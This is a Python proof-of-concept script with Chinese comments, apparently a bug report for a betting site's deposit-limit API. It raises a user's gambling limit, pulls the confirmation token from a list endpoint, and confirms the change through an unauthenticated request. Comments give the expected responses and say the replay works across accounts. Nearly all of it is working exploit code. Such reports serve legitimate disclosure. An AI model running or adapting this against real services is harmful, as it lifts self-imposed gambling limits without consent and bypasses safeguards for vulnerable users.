import json, re, hashlib, time, requests

BASE = "https://platform.safecasino.com"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0 Safari/537.36"
TOKEN = "<自有账号 JWT>"

s = requests.Session(); s.trust_env = False          # 直连，避免代理改写字节
H = {'User-Agent': UA, 'Accept': 'application/json, text/plain, */*',
     'Authorization': 'Bearer ' + TOKEN, 'Content-Type': 'application/json'}

# 1) 造待确认行：对已生效限额写入更大的 amount
s.post(BASE + "/api/v2/user/limits/bulk-upsert", headers=H,
       data=json.dumps({"limits": [{"type": 1, "periodType": 1, "amount": 800}]}), timeout=40)

# 2) 从 list 里取明文 token
items = s.get(BASE + "/api/v2/user/limits/list", headers=H, timeout=40).json()['data']['items']
row = [x for x in items if x['status'] == 5][0]
lid = row['id']
tok = re.search(r'ConfirmationToken%5D=([A-Z]+)', row['confirmationUrl']).group(1)
print("pending id=%s token=%s newLimitAmount=%s" % (lid, tok, row['newLimitAmount']))

# 3) 核心：完全匿名、无 Cookie、空 body
r = requests.post(BASE + "/api/v2/user/limits/confirm/%d/%s" % (lid, tok),
                  headers={'User-Agent': UA, 'Accept': 'application/json',
                           'Content-Type': 'application/json'},
                  data=b'', timeout=40)
print("anon confirm ->", r.status_code, len(r.content), hashlib.md5(r.content).hexdigest(), r.text)
# 期望 200 / 38B / md5=ca6bc310bef745145b5bc540736bc096  {"status":"ok","code":200,"data":null}

# 4) 落盘复核
it = s.get(BASE + "/api/v2/user/limits/get/%d" % lid, headers=H, timeout=40).json()['data']['item']
print("after: status=%s limitAmount=%s newLimitAmount=%s isConfirmable=%s"
      % (it['status'], it['limitAmount'], it['newLimitAmount'], it['isConfirmable']))
# 期望 status=1, limitAmount=newLimitAmount(800.0), newLimitAmount=None

# 5) 跨主体对照：换任意另一个账号的 Bearer 重放同一请求，响应逐字节相同
#    （同样 200/38B，接收方读到 status 5->1 且额度已被覆盖）

# 判据微分：
#   错误 token  -> 500/162B  "Wrong confirmation token, the request may have expired."
#   错误 id     -> 200/60B   {"status":"fail","code":404,"message":"Not found"}
#   匿名 list/get/update/disable/bulk-upsert -> 200/274B apiErrorCode:32 (鉴权墙正常)
#   跨主体 get  -> 403/80B   {"code":403,"message":"Forbidden"}